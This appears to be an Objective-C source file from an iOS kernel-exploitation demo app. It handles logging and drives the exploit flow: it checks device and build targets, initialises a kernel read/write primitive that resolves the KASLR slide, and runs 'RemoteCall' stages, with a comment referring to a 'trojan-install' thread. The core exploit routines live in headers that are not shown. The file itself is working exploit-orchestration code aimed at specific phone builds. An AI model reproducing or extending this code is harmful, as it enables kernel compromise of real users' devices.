#import "bridging_header.h"
#import "bulk_session_lease.h"
#import "demo_log.h"
#import "demo_target.h"
#import "remotecall/duo_milestone.h"
#import "remotecall/duo_worker_io.h"
#import "krw.h"
#import "rc_compat.h"
#import "remotecall.h"

#import <errno.h>
#import <fcntl.h>
#import <limits.h>
#import <pthread.h>
#import <stdarg.h>
#import <stdio.h>
#import <string.h>
#import <sys/time.h>
#import <unistd.h>

// Asynchronous Demo.log writer.  The caller only copies a line into a
// preallocated ring buffer and returns; a dedicated writer thread performs the
// APFS write(2).  Doing synchronous file I/O on the RemoteCall installer
// thread deadlocked the kernel while the trojan-install call thread was parked
// (watchdog timeout panic, Demo run 4).
#define kDemoLogSlots 4096
#define kDemoLogSlotCapacity 512

typedef struct {
    uint16_t length;
    char text[kDemoLogSlotCapacity];
} DemoLogSlot;

static DemoLogSlot gDemoLogSlots[kDemoLogSlots];
static uint32_t gDemoLogHead;
static uint32_t gDemoLogTail;
static uint32_t gDemoLogDropped;
static pthread_mutex_t gDemoLogMutex = PTHREAD_MUTEX_INITIALIZER;
static pthread_cond_t gDemoLogCond = PTHREAD_COND_INITIALIZER;
static pthread_t gDemoLogThread;
static int gDemoLogStarted;
static char gDemoLogPath[PATH_MAX];

static void *DemoLogWriterMain(void *argument)
{
    (void)argument;
    int fd = open(gDemoLogPath, O_WRONLY | O_CREAT | O_APPEND, 0600);
    for (;;) {
        DemoLogSlot slot;
        pthread_mutex_lock(&gDemoLogMutex);
        while (gDemoLogTail == gDemoLogHead) {
            struct timespec deadline;
            clock_gettime(CLOCK_REALTIME, &deadline);
            deadline.tv_nsec += 100 * 1000 * 1000;
            if (deadline.tv_nsec >= 1000000000L) {
                deadline.tv_sec += 1;
                deadline.tv_nsec -= 1000000000L;
            }
            pthread_cond_timedwait(&gDemoLogCond, &gDemoLogMutex, &deadline);
        }
        slot = gDemoLogSlots[gDemoLogTail];
        gDemoLogTail = (gDemoLogTail + 1) % kDemoLogSlots;
        pthread_mutex_unlock(&gDemoLogMutex);

        if (fd < 0) continue;
        const char *cursor = slot.text;
        size_t remaining = slot.length;
        while (remaining != 0) {
            ssize_t written = write(fd, cursor, remaining);
            if (written < 0 && errno == EINTR) continue;
            if (written <= 0) break;
            cursor += written;
            remaining -= (size_t)written;
        }
    }
    return NULL;
}

static void DemoLogEnsureStarted(void)
{
    pthread_mutex_lock(&gDemoLogMutex);
    if (!gDemoLogStarted) {
        NSString *path = [NSHomeDirectory()
            stringByAppendingPathComponent:@"Documents/Demo.log"];
        const char *fsPath = path.fileSystemRepresentation;
        if (fsPath) {
            strlcpy(gDemoLogPath, fsPath, sizeof(gDemoLogPath));
            if (pthread_create(&gDemoLogThread, NULL, DemoLogWriterMain,
                               NULL) == 0) {
                pthread_detach(gDemoLogThread);
                gDemoLogStarted = 1;
            }
        }
    }
    pthread_mutex_unlock(&gDemoLogMutex);
}

static void DemoLogEnqueue(const char *text, size_t length)
{
    if (!text || length == 0) return;
    DemoLogEnsureStarted();
    BOOL truncated = NO;
    if (length >= kDemoLogSlotCapacity) {
        length = kDemoLogSlotCapacity - 1;
        truncated = YES;
    }
    pthread_mutex_lock(&gDemoLogMutex);
    uint32_t next = (gDemoLogHead + 1) % kDemoLogSlots;
    if (next == gDemoLogTail) {
        gDemoLogDropped++;
    } else {
        DemoLogSlot *slot = &gDemoLogSlots[gDemoLogHead];
        if (truncated) {
            memcpy(slot->text, text, length - 1);
            slot->text[length - 1] = '\n';
        } else {
            memcpy(slot->text, text, length);
        }
        slot->length = (uint16_t)length;
        gDemoLogHead = next;
        pthread_cond_signal(&gDemoLogCond);
    }
    pthread_mutex_unlock(&gDemoLogMutex);
}

void DemoLog(NSString *line)
{
    const char *utf8 = (line ?: @"").UTF8String ?: "";
    size_t length = strlen(utf8);
    char buffer[kDemoLogSlotCapacity];
    size_t copy = length < sizeof(buffer) - 1 ? length : sizeof(buffer) - 2;
    memcpy(buffer, utf8, copy);
    if (copy == 0 || buffer[copy - 1] != '\n') buffer[copy++] = '\n';
    DemoLogEnqueue(buffer, copy);
}

void RCDemoLog(NSString *format, ...)
{
    va_list args;
    va_start(args, format);
    NSString *message = [[NSString alloc] initWithFormat:format ?: @""
                                                   arguments:args];
    va_end(args);
    struct timeval tv = {0};
    gettimeofday(&tv, NULL);
    struct tm tm = {0};
    localtime_r(&tv.tv_sec, &tm);
    char clock[32] = {0};
    strftime(clock, sizeof(clock), "%H:%M:%S", &tm);
    const char *text = (message ?: @"").UTF8String ?: "";
    char buffer[kDemoLogSlotCapacity];
    int count = snprintf(buffer, sizeof(buffer), "%s.%03d  [rc] %s\n",
                         clock, (int)(tv.tv_usec / 1000), text);
    if (count <= 0) return;
    size_t length = (size_t)count < sizeof(buffer) ? (size_t)count
                                                    : sizeof(buffer) - 1;
    if (length == sizeof(buffer) - 1) buffer[length - 1] = '\n';
    DemoLogEnqueue(buffer, length);
}

void DemoLogFlush(unsigned timeoutMs)
{
    DemoLogEnsureStarted();
    struct timeval start = {0};
    gettimeofday(&start, NULL);
    uint64_t startMs = (uint64_t)start.tv_sec * 1000ULL +
        (uint64_t)(start.tv_usec / 1000);
    for (;;) {
        pthread_mutex_lock(&gDemoLogMutex);
        BOOL empty = gDemoLogHead == gDemoLogTail;
        pthread_mutex_unlock(&gDemoLogMutex);
        if (empty) break;
        struct timeval now = {0};
        gettimeofday(&now, NULL);
        uint64_t nowMs = (uint64_t)now.tv_sec * 1000ULL +
            (uint64_t)(now.tv_usec / 1000);
        if (nowMs - startMs >= timeoutMs) break;
        usleep(5000);
    }
    // Give the writer thread a moment to finish the in-flight write.
    usleep(30000);
}

static void ReportRemoteCallStage(void (^report)(DemoPhase), NSInteger stage)
{
    switch (stage) {
        case 0: report(DemoPhaseFind); break;
        case 1: report(DemoPhaseRemoteCall); break;
        case 2: report(DemoPhaseRemoteCall2); break;
        case 3: report(DemoPhaseRemoteCall3); break;
        default: break;
    }
}

static BOOL RunDuo(void (^report)(DemoPhase))
{
    RCDuoWorkerIOPrepareLocalToken();
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        RCDuoWorkerIOServer();
    });

    RCDuoWorkerIO io = {.fd = -1};
    NSError *error = nil;
    BOOL connected = RCDuoWorkerIOConnect(&io, NULL, &error);
    BOOL attached = connected && krw_duo_attach_worker_io(&io, &error);
    BOOL passed = attached && krw_duo_remote_call(^(NSInteger stage) {
        ReportRemoteCallStage(report, stage);
    }, ^(NSString *line) {
        DemoLog(line);
    }, &error);

    if (attached) krw_duo_detach_worker_io();
    if (io.fd >= 0 && !krw_duo_worker_io_quarantined()) {
        RCDuoWorkerIOQuiesce(&io, NULL);
        RCDuoWorkerIOClose(&io);
    }
    if (!passed) {
        DemoLog([NSString stringWithFormat:@"Duo RemoteCall failed: %@",
            error.localizedDescription ?: @"unknown error"]);
    }
    return passed;
}

static BOOL RunLegacy(KRWInfo info, void (^report)(DemoPhase))
{
    rc_compat_init(info.kernelSlide);

    NSString *error = nil;
    if (!RCBulkSessionBegin(&error)) {
        DemoLog([NSString stringWithFormat:
            @"bulk session begin failed; reboot before retrying: %@", error]);
        return NO;
    }

    int status = rc_run(^(NSInteger stage) {
        ReportRemoteCallStage(report, stage);
    });

    NSString *endError = nil;
    if (!RCBulkSessionEnd(&endError)) {
        DemoLog([NSString stringWithFormat:
            @"bulk session end failed; reboot before retrying: %@", endError]);
        return NO;
    }
    if (status != 0) {
        DemoLog([NSString stringWithFormat:@"RemoteCall failed: %d", status]);
        return NO;
    }
    return YES;
}

void RemoteCallRun(void (^phase)(DemoPhase))
{
    void (^report)(DemoPhase) = [phase copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        NSString *machine = nil;
        NSString *build = nil;
        RCDemoTarget target = RCDemoCurrentTarget(&machine, &build);
        if (target == RCDemoTargetUnsupported) {
            DemoLog([NSString stringWithFormat:@"unsupported target %@/%@",
                machine, build]);
            report(DemoPhaseFailed);
            return;
        }

        if (target == RCDemoTargetLegacy24B156 ||
            target == RCDemoTargetPhone15_24A446) {
            NSString *error = nil;
            if (!RCBulkSessionAdmit(&error)) {
                DemoLog(error);
                report(DemoPhaseFailed);
                return;
            }
        }

        report(DemoPhaseKASLR);
        int status = krw_init(^(NSString *line) {
            DemoLog(line);
            if ([line containsString:@"KASLR RESOLVED"] ||
                [line containsString:@"KASLR CACHE HIT"]) {
                report(DemoPhaseExploit);
            }
        });
        if (status != KRWStatusOK) {
            DemoLog([NSString stringWithFormat:@"krw_init failed: %@",
                krw_last_error()]);
            report(DemoPhaseFailed);
            return;
        }

        KRWInfo info = krw_info();
        DemoLog([NSString stringWithFormat:@"krw ready slide=%#llx base=%#llx",
            info.kernelSlide, info.kernelBase]);

        BOOL x1RemoteCall = target == RCDemoTargetDuo24A94425 ||
            target == RCDemoTargetX1Phone24A446;
        BOOL passed = x1RemoteCall ? RunDuo(report) :
            RunLegacy(info, report);
        DemoLogFlush(1500);
        report(passed ? DemoPhaseDone : DemoPhaseFailed);
    });
}
